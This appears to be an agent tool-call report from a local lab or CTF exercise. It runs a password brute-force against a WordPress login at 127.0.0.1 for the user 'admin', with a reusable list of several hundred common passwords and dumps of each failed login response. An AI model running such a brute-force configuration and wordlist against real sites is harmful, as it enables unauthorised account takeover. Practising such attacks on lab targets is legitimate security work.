# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mq6tVcmBRhWjeEhYSmvt3SEcwv
- **Identifier**: wp_login_brute5

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
exclude-code: "200"
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 500
method: GET
packet: "POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\n\r\nlog=admin&pwd={{params(pwd)}}&wp-submit=Log+In&redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F&testcookie=1"
query: {}
redirect-times: 3
runtime_id: d3b52d09-e3d2-4a79-86d2-b79f466c1a0c
timeout: 10
variables:
    pwd:
        - "1"
        - "12"
        - "123"
        - "1234"
        - "12345"
        - "123456"
        - "1234567"
        - "12345678"
        - "123456789"
        - "1234567890"
        - "0000"
        - "1111"
        - "2222"
        - "3333"
        - "4444"
        - "5555"
        - "6666"
        - "7777"
        - "8888"
        - "9999"
        - "121212"
        - "123123"
        - "112233"
        - "777777"
        - "000000"
        - qwerty
        - qwerty123
        - qwe123
        - asd123
        - zxc123
        - 123qwe
        - abc
        - abcd
        - abc123
        - abc1234
        - abcd1234
        - 1a2b3c
        - a123456
        - password
        - password1
        - password12
        - password123
        - password1234
        - pass
        - pass1
        - pass123
        - pass1234
        - p@ssw0rd
        - p@ssword
        - passw0rd
        - PASSWORD
        - admin1
        - admin12
        - admin123
        - admin1234
        - admin12345
        - admin123456
        - administrator
        - root
        - root1
        - root123
        - root1234
        - toor
        - toor123
        - user1
        - user123
        - guest
        - guest123
        - test
        - test1
        - test123
        - test1234
        - testing
        - demo
        - demo123
        - example123
        - sample123
        - default
        - default123
        - welcome
        - welcome1
        - welcome123
        - welc0me
        - w3lc0m3
        - welcome2024
        - welcome2026
        - admin2024
        - admin2025
        - admin2026
        - wordpress
        - wordpress1
        - wordpress123
        - wordpress1234
        - wordpress.
        - wordpress!
        - wpadmin
        - wp-admin
        - wpuser
        - wp123
        - wp1234
        - rce
        - rce1
        - rce123
        - rce2024
        - rce2026
        - RCE
        - RCE123
        - Rce@123
        - flag
        - flag1
        - flag123
        - flag2024
        - flag2026
        - FLAG
        - Flag123
        - ctf
        - ctf1
        - ctf123
        - ctf2024
        - ctf2026
        - CTF
        - pwn
        - pwn123
        - pwned
        - hacker
        - hack
        - hack123
        - hacker123
        - hackme
        - hackme123
        - exploit
        - exploit123
        - security
        - security123
        - insecure
        - insecure123
        - vulnerable
        - vulnerable123
        - unsafe
        - n0tsecure
        - notsecure
        - s3cret
        - s3cr3t
        - s3cr3t!
        - secret
        - secret1
        - secret123
        - secret1234
        - secret!
        - SECRET
        - Secret123
        - master
        - master123
        - master!
        - letmein
        - letmein1
        - letmein123
        - letmein!
        - changeme
        - changeme1
        - changeme123
        - changeme!
        - freedom
        - freedom123
        - dragon
        - dragon123
        - monkey
        - monkey123
        - superman
        - superman123
        - batman
        - batman123
        - football
        - football123
        - baseball
        - baseball123
        - soccer
        - soccer123
        - hockey
        - hockey123
        - starwars
        - starwars1
        - trustno1
        - shadow
        - shadow123
        - michael
        - michael1
        - jessica
        - hunter
        - hunter1
        - ranger
        - buster
        - killer
        - george
        - andrew
        - charlie
        - jordan
        - harley
        - whatever
        - qazwsx
        - qazwsx123
        - 1q2w3e
        - 1q2w3e4r
        - 1q2w3e4r5t
        - 1qaz2wsx
        - 1qaz2wsx3edc
        - qazxsw
        - qazxsw123
        - zaq12wsx
        - zaq12wsx!
        - 1234qwer
        - qwer1234
        - q1w2e3
        - q1w2e3r4
        - 12qwas
        - 12qwaszx
        - 1qaz!QAZ
        - 1234abcd
        - 1234!@#$
        - '!@#$%^&*'
        - 123!@#
        - abc!@#
        - qwe!@#
        - hello
        - hello1
        - hello123
        - hola
        - hola123
        - chile
        - chile123
        - Chile123
        - espana
        - espana123
        - admin@123
        - admin@2024
        - admin@2026
        - admin#123
        - admin!123
        - Admin123
        - Admin@123
        - Admin1234
        - ADMIN123
        - pass123
        - Pass123
        - PASS123
        - pass@123
        - pass!123
        - Pass@123
        - pass2024
        - pass2026
        - p@ss2024
        - p@ss2026
        - adminpass
        - adminpassword
        - admin_pass
        - adminpassword1
        - testpass
        - testpassword
        - test_pass
        - rootpass
        - rootpassword
        - root_pass
        - userpass
        - defaultpass
        - docker
        - docker1
        - docker123
        - dockerpass
        - dockertest
        - mysql
        - mysql123
        - apache
        - apache1
        - apache123
        - nginx
        - nginx123
        - php
        - php123
        - linux
        - linux123
        - debian
        - debian1
        - debian123
        - q1w2e3r4t5
        - 12qwaszx!
        - Hello123
        - Hello1234
        - helloworld
        - helloworld123
        - espana123456
        - Wordpress!
        - Wordpress1
        - Wordpress123
        - W0rdpress
        - W0rdpress1
        - W0rdpress123
        - w0rdpress
        - wordpass
        - wordpass123
        - P@ssw0rd!
        - P@ssw0rd1
        - P@ssw0rd123
        - Passw0rd!
        - Passw0rd1
        - Passw0rd123
        - pAssw0rd
        - Passw0rd
        - Password!
        - Password1!
        - Password123!
        - passw0rd!
        - passw0rd123
        - "1234554321"
        - "9876543210"
        - "0123456789"
        - "12345678910"
        - "12341234"
        - a1b2c3d4
        - aa123456
        - iloveyou
        - iloveyou1
        - iloveyou123
        - sunshine
        - sunshine1
        - sunshine123
        - princess
        - princess1
        - princess123
        - summer
        - summer1
        - summer123
        - summer2024
        - summer2026
        - winter
        - winter2024
        - winter2026
        - spring
        - autumn
        - november
        - december
        - january
        - february
        - march
        - april
        - may
        - june
        - july
        - august
        - september
        - october
        - admin1234!
        - Test123
        - Test1234
        - Test123!
        - Testing1
        - Testing123
        - Testpass
        - Testpass123
        - test@123
        - test!123
        - test2024
        - test2026
        - dev123
        - dev1234
        - devpass
        - devpassword
        - local
        - local123
        - localhost
        - localpass
        - localpassword
        - sandbox
        - sandbox123
        - sandbox!
        - ctfadmin
        - ctfpass
        - ctfpassword
        - flagadmin
        - flagpass
        - flagpassword
        - rceadmin
        - rcepass
        - rcepassword
        - wp-admin123
        - wpsite
        - wpsite123
        - wpblog
        - wpblog123
        - wordpress12345
        - wordpress2024
        - wordpress2026
        - admin@wordpress
        - admin_rce
        - admin.flag
        - rce.flag
        - flag.rce
        - 123456789a
        - a1234567
        - abcd123
        - abcde1
        - abcdef123
        - 987654321a
        - 1a2b3c4d5e
        - a1b2c3d4e5f6
        - asdasd123
        - zxczxc123
        - qweqwe123
        - p1ssw0rd
        - pa5sword
        - passward
        - passwrd
        - pasword
        - passward1
        - passwrod
        - adimin
        - adm1n
        - adm1n123
        - adm1n2024
        - adm1n!
        - admin-
        - admin_
        - admin.
        - admin*
        - admin/
        - admin\
        - admin|
        - admin~
        - admin`
        - admin+
        - admin=
        - admin<
        - admin>
        - admin[
        - admin]
        - admin{
        - admin}
        - admin;
        - admin'
        - admin"
        - admin,
        - admin?
        - "1"
        - "11"
        - "111"
        - "1111"
        - "11111"
        - "1234"
        - "12345"
        - "123456"
        - "1234567"
        - "12345678"
        - "123456789"
        - "1234567890"
        - "0987654321"
        - "1122334455"
        - "999999999"
        - "555555555"
        - "1111111111"
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 458,
  "items": [
    {
      "artifact_error": null,
      "body_size": 9488,
      "duration_ms": 75,
      "filter_reason": "excluded-code",
      "filtered": true,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/wp-login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\nContent-Length: 94\r\n\r\nlog=admin\u0026pwd=1\u0026wp-submit=Log+In\u0026redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F\u0026testcookie=1",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 293,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:12:48 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nExpires: Wed, 11 Jan 1984 05:00:00 GMT\r\nCache-Control: no-cache, must-revalidate, max-age=0, no-store, private\r\nSet-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly\r\nX-Frame-Options: SAMEORIGIN\r\nContent-Security-Policy: frame-ancestors 'self';\r\nReferrer-Policy: strict-origin-when-cross-origin\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 9468\r\n\r\n\u003c!DOCTYPE html\u003e\n\t\u003chtml lang=\"es-CL\"\u003e\n\t\u003chead\u003e\n\t\u003cmeta http-equiv=\"Content-Type\" content=\"text/html; charset=UTF-8\" /\u003e\n\t\u003ctitle\u003eIniciar sesión \u0026lsaquo; RCE \u0026#8212; WordPress\u003c/title\u003e\n\t\u003cmeta name='robots' content='max-image-preview:large, noindex, noarchive' /\u003e\n\u003clink rel='stylesheet' href='http://localhost/wp-admin/load-styles.php?c=0\u0026amp;dir=ltr\u0026amp;load%5Bchunk_0%5D=dashicons,buttons,forms,l10n,wp-base-styles,wp-tooltip,login\u0026amp;ver=7.1.5' media='all' /\u003e\n\t\u003cmeta name='referrer' content='strict-origin-when-cross-origin' /\u003e\n\t\t\u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n\t\t\u003c/head\u003e\n\t\u003cbody class=\"login no-js login-action-login wp-core-ui admin-color-modern locale-es-cl\"\u003e\n\t\u003cscript\u003e\ndocument.body.className = document.body.className.replace('no-js','js');\n\u003c/script\u003e\n\n\t\t\t\t\u003ch1 class=\"screen-reader-text\"\u003eIniciar sesión\u003c/h1\u003e\n\t\t\t\u003cdiv id=\"login\"\u003e\n\t\t\u003ch1 role=\"presentation\" class=\"wp-login-logo\"\u003e\u003ca href=\"https://wordpress.org/\"\u003eFunciona con WordPress\u003c/a\u003e\u003c/h1\u003e\n\t\u003cdiv id=\"login_error\" class=\"notice notice-error\"\u003e\u003cp\u003e\u003cstrong\u003eError\u003c/strong\u003e: la contraseña que has introducido para el nombre de usuario \u003cstrong\u003eadmin\u003c/strong\u003e no es correcta. \u003ca href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\u003c/p\u003e\u003c/div\u003e\n\t\t\u003cform name=\"loginform\" id=\"loginform\" action=\"http://localhost/wp-login.php\" method=\"post\"\u003e\n\t\t\t\u003cp\u003e\n\t\t\t\t\u003clabel for=\"user_login\"\u003eNombre de usuario o correo electrónico\u003c/label\u003e\n\t\t\t\t\u003cinput type=\"text\" name=\"log\" id=\"user_login\" aria-describedby=\"login_error\" class=\"input ltr\" value=\"admin\" size=\"20\" autocapitalize=\"off\" autocomplete=\"username\" required=\"required\" /\u003e\n\t\t\t\u003c/p\u003e\n\n\t\t\t\u003cdiv class=\"user-pass-wrap\"\u003e\n\t\t\t\t\u003clabel for=\"user_pass\"\u003eContraseña\u003c/label\u003e\n\t\t\t\t\u003cdiv class=\"wp-pwd\"\u003e\n\t\t\t\t\t\u003cinput type=\"password\" name=\"pwd\" id=\"user_pass\" aria-describedby=\"login_error\" class=\"input password-input ltr\" value=\"\" size=\"20\" autocomplete=\"current-password\" spellcheck=\"false\" required=\"required\" /\u003e\n\t\t\t\t\t\u003cbutton type=\"button\" class=\"button button-secondary wp-hide-pw hide-if-no-js\" data-toggle=\"0\" aria-label=\"Mostrar clave\"\u003e\n\t\t\t\t\t\t\u003cspan class=\"dashicons dashicons-visibility\" aria-hidden=\"true\"\u003e\u003c/span\u003e\n\t\t\t\t\t\u003c/button\u003e\n\t\t\t\t\u003c/div\u003e\n\t\t\t\u003c/div\u003e\n\t\t\t\t\t\t\t\t\t\u003cp class=\"forgetmenot\"\u003e\n\t\t\t\t\u003cinput name=\"rememberme\" type=\"checkbox\" id=\"rememberme\" value=\"forever\"  /\u003e\n\t\t\t\t\u003clabel for=\"rememberme\"\u003eRecuérdame\u003c/label\u003e\n\t\t\t\t\u003cspan class=\"wp-tooltip wp-is-toggletip\"\u003e\n\t\t\t\t\u003cbutton aria-haspopup=\"dialog\" aria-label=\"Ayuda\" class=\"wp-tooltip__toggle\" popovertarget=\"rememberme-help-toggletip\" type=\"button\"\u003e\u003cspan aria-hidden=\"true\" class=\"dashicons dashicons-editor-help\"\u003e\u003c/span\u003e\u003c/button\u003e\n\t\t\t\t\u003cspan popover=\"auto\" id=\"rememberme-help-toggletip\" class=\"wp-tooltip__bubble\" role=\"dialog\" aria-label=\"Ayuda\" tabindex=\"-1\" autofocus\u003e\u003cspan id=\"rememberme-help-toggletip-text\" class=\"wp-tooltip__text\"\u003eSi seleccionas “Recuérdame”, se alarga el tiempo que pasa hasta que se te pida que vuelvas a iniciar sesión en este dispositivo. Para mantener tu cuenta segura, usa esta opción solo en tus dispositivos personales.\u003c/span\u003e\u003cbutton type=\"button\" class=\"wp-tooltip__close\" popovertarget=\"rememberme-help-toggletip\" popovertargetaction=\"hide\" aria-label=\"Cerrar\"\u003e\u003cspan class=\"dashicons dashicons-no-alt\" aria-hidden=\"true\"\u003e\u003c/span\u003e\u003c/button\u003e\u003c/span\u003e\u003c/span\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cp class=\"submit\"\u003e\n\t\t\t\t\u003cinput type=\"submit\" name=\"wp-submit\" id=\"wp-submit\" class=\"button button-primary button-large\" value=\"Iniciar sesión\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"redirect_to\" value=\"http://localhost/wp-admin/\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"testcookie\" value=\"1\" /\u003e\n\t\t\t\u003c/p\u003e\n\t\t\u003c/form\u003e\n\n\t\t\t\t\t\u003cp id=\"nav\"\u003e\n\t\t\t\t\u003ca class=\"wp-login-lost-password\" href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cscript\u003e\nfunction wp_attempt_focus() {setTimeout( function() {try {d = document.getElementById( \"user_pass\" ); d.value = \"\";d.focus(); d.select();} catch( er ) {}}, 200);}\nwp_attempt_focus();\nif ( typeof wpOnload === 'function' ) { wpOnload() }\n\u003c/script\u003e\n\t\t\u003cp id=\"backtoblog\"\u003e\n\t\t\t\u003ca href=\"http://localhost/\"\u003e\u0026larr; Ir a RCE\u003c/a\u003e\t\t\u003c/p\u003e\n\t\t\t\u003c/div\u003e\n\t\t\t\t\u003cdiv class=\"language-switcher\"\u003e\n\t\t\t\t\u003cform id=\"language-switcher\" method=\"get\"\u003e\n\n\t\t\t\t\t\u003clabel for=\"language-switcher-locales\"\u003e\n\t\t\t\t\t\tIdioma\u003cspan class=\"dashicons dashicons-translation\" aria-hidden=\"true\"\u003e\u003c/span\u003e\n\t\t\t\t\t\u003c/label\u003e\n\n\t\t\t\t\t\u003cselect name=\"wp_lang\" id=\"language-switcher-locales\"\u003e\u003coption value=\"en_US\" lang=\"en\" data-installed=\"1\"\u003eEnglish (United States)\u003c/option\u003e\n\u003coption value=\"es_CL\" lang=\"es\" selected='selected' data-installed=\"1\"\u003eEspañol de Chile\u003c/option\u003e\u003c/select\u003e\n\t\t\t\t\t\n\t\t\t\t\t\n\t\t\t\t\t\n\t\t",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2082425230.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:12:48 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nExpires: Wed, 11 Jan 1984 05:00:00 GMT\r\nCache-Control: no-cache, must-revalidate, max-age=0, no-store, private\r\nSet-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly\r\nX-Frame-Options: SAMEORIGIN\r\nContent-Security-Policy: frame-ancestors 'self';\r\nReferrer-Policy: strict-origin-when-cross-origin\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 9468\r\n\r\n\u003c!DOCTYPE html\u003e\n\t\u003chtml lang=\"es-CL\"\u003e\n\t\u003chead\u003e\n\t\u003cmeta http-equiv=\"Content-Type\" content=\"text/html; charset=UTF-8\" /\u003e\n\t\u003ctitle\u003eIniciar sesión \u0026lsaquo; RCE \u0026#8212; WordPress\u003c/title\u003e\n\t\u003cmeta name='robots' content='max-image-preview:large, noindex, noarchive' /\u003e\n\u003clink rel='stylesheet' href='http://localhost/wp-admin/load-styles.php?c=0\u0026amp;dir=ltr\u0026amp;load%5Bchunk_0%5D=dashicons,buttons,forms,l10n,wp-base-styles,wp-tooltip,login\u0026amp;ver=7.1.5' media='all' /\u003e\n\t\u003cmeta name='referrer' content='strict-origin-when-cross-origin' /\u003e\n\t\t\u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n\t\t\u003c/head\u003e\n\t\u003cbody class=\"login no-js login-action-login wp-core-ui admin-color-modern locale-es-cl\"\u003e\n\t\u003cscript\u003e\ndocument.body.className = document.body.className.replace('no-js','js');\n\u003c/script\u003e\n\n\t\t\t\t\u003ch1 class=\"screen-reader-text\"\u003eIniciar sesión\u003c/h1\u003e\n\t\t\t\u003cdiv id=\"login\"\u003e\n\t\t\u003ch1 role=\"presentation\" class=\"wp-login-logo\"\u003e\u003ca href=\"https://wordpress.org/\"\u003eFunciona con WordPress\u003c/a\u003e\u003c/h1\u003e\n\t\u003cdiv id=\"login_error\" class=\"notice notice-error\"\u003e\u003cp\u003e\u003cstrong\u003eError\u003c/strong\u003e: la contraseña que has introducido para el nombre de usuario \u003cstrong\u003eadmin\u003c/strong\u003e no es correcta. \u003ca href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\u003c/p\u003e\u003c/div\u003e\n\t\t\u003cform name=\"loginform\" id=\"loginform\" action=\"http://localhost/wp-login.php\" method=\"post\"\u003e\n\t\t\t\u003cp\u003e\n\t\t\t\t\u003clabel for=\"user_login\"\u003eNombre de usuario o correo electrónico\u003c/label\u003e\n\t\t\t\t\u003cinput type=\"text\" name=\"log\" id=\"user_login\" aria-describedby=\"login_error\" class=\"input ltr\" value=\"admin\" size=\"20\" autocapitalize=\"off\" autocomplete=\"username\" required=\"required\" /\u003e\n\t\t\t\u003c/p\u003e\n\n\t\t\t\u003cdiv class=\"user-pass-wrap\"\u003e\n\t\t\t\t\u003clabel for=\"user_pass\"\u003eContraseña\u003c/label\u003e\n\t\t\t\t\u003cdiv class=\"wp-pwd\"\u003e\n\t\t\t\t\t\u003cinput type=\"password\" name=\"pwd\" id=\"user_pass\" aria-describedby=\"login_error\" class=\"input password-input ltr\" value=\"\" size=\"20\" autocomplete=\"current-password\" spellcheck=\"false\" required=\"required\" /\u003e\n\t\t\t\t\t\u003cbutton type=\"button\" class=\"button button-secondary wp-hide-pw hide-if-no-js\" data-toggle=\"0\" aria-label=\"Mostrar clave\"\u003e\n\t\t\t\t\t\t\u003cspan class=\"dashicons dashicons-visibility\" aria-hidden=\"true\"\u003e\u003c/span\u003e\n\t\t\t\t\t\u003c/button\u003e\n\t\t\t\t\u003c/div\u003e\n\t\t\t\u003c/div\u003e\n\t\t\t\t\t\t\t\t\t\u003cp class=\"forgetmenot\"\u003e\n\t\t\t\t\u003cinput name=\"rememberme\" type=\"checkbox\" id=\"rememberme\" value=\"forever\"  /\u003e\n\t\t\t\t\u003clabel for=\"rememberme\"\u003eRecuérdame\u003c/label\u003e\n\t\t\t\t\u003cspan class=\"wp-tooltip wp-is-toggletip\"\u003e\n\t\t\t\t\u003cbutton aria-haspopup=\"dialog\" aria-label=\"Ayuda\" class=\"wp-tooltip__toggle\" popovertarget=\"rememberme-help-toggletip\" type=\"button\"\u003e\u003cspan aria-hidden=\"true\" class=\"dashicons dashicons-editor-help\"\u003e\u003c/span\u003e\u003c/button\u003e\n\t\t\t\t\u003cspan popover=\"auto\" id=\"rememberme-help-toggletip\" class=\"wp-tooltip__bubble\" role=\"dialog\" aria-label=\"Ayuda\" tabindex=\"-1\" autofocus\u003e\u003cspan id=\"rememberme-help-toggletip-text\" class=\"wp-tooltip__text\"\u003eSi seleccionas “Recuérdame”, se alarga el tiempo que pasa hasta que se te pida que vuelvas a iniciar sesión en este dispositivo. Para mantener tu cuenta segura, usa esta opción solo en tus dispositivos personales.\u003c/span\u003e\u003cbutton type=\"button\" class=\"wp-tooltip__close\" popovertarget=\"rememberme-help-toggletip\" popovertargetaction=\"hide\" aria-label=\"Cerrar\"\u003e\u003cspan class=\"dashicons dashicons-no-alt\" aria-hidden=\"true\"\u003e\u003c/span\u003e\u003c/button\u003e\u003c/span\u003e\u003c/span\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cp class=\"submit\"\u003e\n\t\t\t\t\u003cinput type=\"submit\" name=\"wp-submit\" id=\"wp-submit\" class=\"button button-primary button-large\" value=\"Iniciar sesión\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"redirect_to\" value=\"http://localhost/wp-admin/\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"testcookie\" value=",
      "response_received": true,
      "response_size": 9981,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32828/wp-login.php"
    },
    {
      "artifact_error": null,
      "body_size": 9488,
      "duration_ms": 52,
      "filter_reason": "excluded-code",
      "filtered": true,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/wp-login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\nContent-Length: 95\r\n\r\nlog=admin\u0026pwd=12\u0026wp-submit=Log+In\u0026redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F\u0026testcookie=1",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 294,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:12:48 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nExpires: Wed, 11 Jan 1984 05:00:00 GMT\r\nCache-Control: no-cache, must-revalidate, max-age=0, no-store, private\r\nSet-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly\r\nX-Frame-Options: SAMEORIGIN\r\nContent-Security-Policy: frame-ancestors 'self';\r\nReferrer-Policy: strict-origin-when-cross-origin\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 9468\r\n\r\n\u003c!DOCTYPE html\u003e\n\t\u003chtml lang=\"es-CL\"\u003e\n\t\u003chead\u003e\n\t\u003cmeta http-equiv=\"Content-Type\" content=\"text/html; charset=UTF-8\" /\u003e\n\t\u003ctitle\u003eIniciar sesión \u0026lsaquo; RCE \u0026#8212; WordPress\u003c/title\u003e\n\t\u003cmeta name='robots' content='max-image-preview:large, noindex, noarchive' /\u003e\n\u003clink rel='stylesheet' href='http://localhost/wp-admin/load-styles.php?c=0\u0026amp;dir=ltr\u0026amp;load%5Bchunk_0%5D=dashicons,buttons,forms,l10n,wp-base-styles,wp-tooltip,login\u0026amp;ver=7.1.5' media='all' /\u003e\n\t\u003cmeta name='referrer' content='strict-origin-when-cross-origin' /\u003e\n\t\t\u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n\t\t\u003c/head\u003e\n\t\u003cbody class=\"login no-js login-action-login wp-core-ui admin-color-modern locale-es-cl\"\u003e\n\t\u003cscript\u003e\ndocument.body.className = document.body.className.replace('no-js','js');\n\u003c/script\u003e\n\n\t\t\t\t\u003ch1 class=\"screen-reader-text\"\u003eIniciar sesión\u003c/h1\u003e\n\t\t\t\u003cdiv id=\"login\"\u003e\n\t\t\u003ch1 role=\"presentation\" class=\"wp-login-logo\"\u003e\u003ca href=\"https://wordpress.org/\"\u003eFunciona con WordPress\u003c/a\u003e\u003c/h1\u003e\n\t\u003cdiv id=\"login_error\" class=\"notice notice-error\"\u003e\u003cp\u003e\u003cstrong\u003eError\u003c/strong\u003e: la contraseña que has introducido para el nombre de usuario \u003cstrong\u003eadmin\u003c/strong\u003e no es correcta. \u003ca href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\u003c/p\u003e\u003c/div\u003e\n\t\t\u003cform name=\"loginform\" id=\"loginform\" action=\"http://localhost/wp-login.php\" method=\"post\"\u003e\n\t\t\t\u003cp\u003e\n\t\t\t\t\u003clabel for=\"user_login\"\u003eNombre de usuario o correo electrónico\u003c/label\u003e\n\t\t\t\t\u003cinput type=\"text\" name=\"log\" id=\"user_login\" aria-describedby=\"login_error\" class=\"input ltr\" value=\"admin\" size=\"20\" autocapitalize=\"off\" autocomplete=\"username\" required=\"required\" /\u003e\n\t\t\t\u003c/p\u003e\n\n\t\t\t\u003cdiv class=\"user-pass-wrap\"\u003e\n\t\t\t\t\u003clabel for=\"user_pass\"\u003eContraseña\u003c/label\u003e\n\t\t\t\t\u003cdiv class=\"wp-pwd\"\u003e\n\t\t\t\t\t\u003cinput type=\"password\" name=\"pwd\" id=\"user_pass\" aria-describedby=\"login_error\" class=\"input password-input ltr\" value=\"\" size=\"20\" autocomplete=\"current-password\" spellcheck=\"false\" required=\"required\" /\u003e\n\t\t\t\t\t\u003cbutton type=\"button\" class=\"button button-secondary wp-hide-pw hide-if-no-js\" data-toggle=\"0\" aria-label=\"Mostrar clave\"\u003e\n\t\t\t\t\t\t\u003cspan class=\"dashicons dashicons-visibility\" aria-hidden=\"true\"\u003e\u003c/span\u003e\n\t\t\t\t\t\u003c/button\u003e\n\t\t\t\t\u003c/div\u003e\n\t\t\t\u003c/div\u003e\n\t\t\t\t\t\t\t\t\t\u003cp class=\"forgetmenot\"\u003e\n\t\t\t\t\u003cinput name=\"rememberme\" type=\"checkbox\" id=\"rememberme\" value=\"forever\"  /\u003e\n\t\t\t\t\u003clabel for=\"rememberme\"\u003eRecuérdame\u003c/label\u003e\n\t\t\t\t\u003cspan class=\"wp-tooltip wp-is-toggletip\"\u003e\n\t\t\t\t\u003cbutton aria-haspopup=\"dialog\" aria-label=\"Ayuda\" class=\"wp-tooltip__toggle\" popovertarget=\"rememberme-help-toggletip\" type=\"button\"\u003e\u003cspan aria-hidden=\"true\" class=\"dashicons dashicons-editor-help\"\u003e\u003c/span\u003e\u003c/button\u003e\n\t\t\t\t\u003cspan popover=\"auto\" id=\"rememberme-help-toggletip\" class=\"wp-tooltip__bubble\" role=\"dialog\" aria-label=\"Ayuda\" tabindex=\"-1\" autofocus\u003e\u003cspan id=\"rememberme-help-toggletip-text\" class=\"wp-tooltip__text\"\u003eSi seleccionas “Recuérdame”, se alarga el tiempo que pasa hasta que se te pida que vuelvas a iniciar sesión en este dispositivo. Para mantener tu cuenta segura, usa esta opción solo en tus dispositivos personales.\u003c/span\u003e\u003cbutton type=\"button\" class=\"wp-tooltip__close\" popovertarget=\"rememberme-help-toggletip\" popovertargetaction=\"hide\" aria-label=\"Cerrar\"\u003e\u003cspan class=\"dashicons dashicons-no-alt\" aria-hidden=\"true\"\u003e\u003c/span\u003e\u003c/button\u003e\u003c/span\u003e\u003c/span\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cp class=\"submit\"\u003e\n\t\t\t\t\u003cinput type=\"submit\" name=\"wp-submit\" id=\"wp-submit\" class=\"button button-primary button-large\" value=\"Iniciar sesión\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"redirect_to\" value=\"http://localhost/wp-admin/\" /\u003e\n\t\t\t\t\t\t\t\t\t\u003cinput type=\"hidden\" name=\"testcookie\" value=\"1\" /\u003e\n\t\t\t\u003c/p\u003e\n\t\t\u003c/form\u003e\n\n\t\t\t\t\t\u003cp id=\"nav\"\u003e\n\t\t\t\t\u003ca class=\"wp-login-lost-password\" href=\"http://localhost/wp-login.php?action=lostpassword\"\u003e¿Olvidaste tu contraseña?\u003c/a\u003e\t\t\t\u003c/p\u003e\n\t\t\t\u003cscript\u003e\nfunction wp_attempt_focus() {setTimeout( function() {try {d = document.getElementById( \"user_pass\" ); d.value = \"\";d.focus(); d.select();} catch( er ) {}}, 200);}\nwp_attempt_focus();\nif ( typeof wpOnload === 'function' ) { wpOnload() }\n\u003c/script\u003e\n\t\t\u003cp id=\"backtoblog\"\u003e\n\t\t\t\u003ca href=\"http://localhost/\"\u003e\u0026larr; Ir a RCE\u003c/a\u003e\t\t\u003c/p\u003e\n\t\t\t\u003c/div

... [truncated 2330975 tokens, 6142422 bytes and 16516 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

.php | 200 | 9488 | 45ms | excluded-code
188 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
189 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
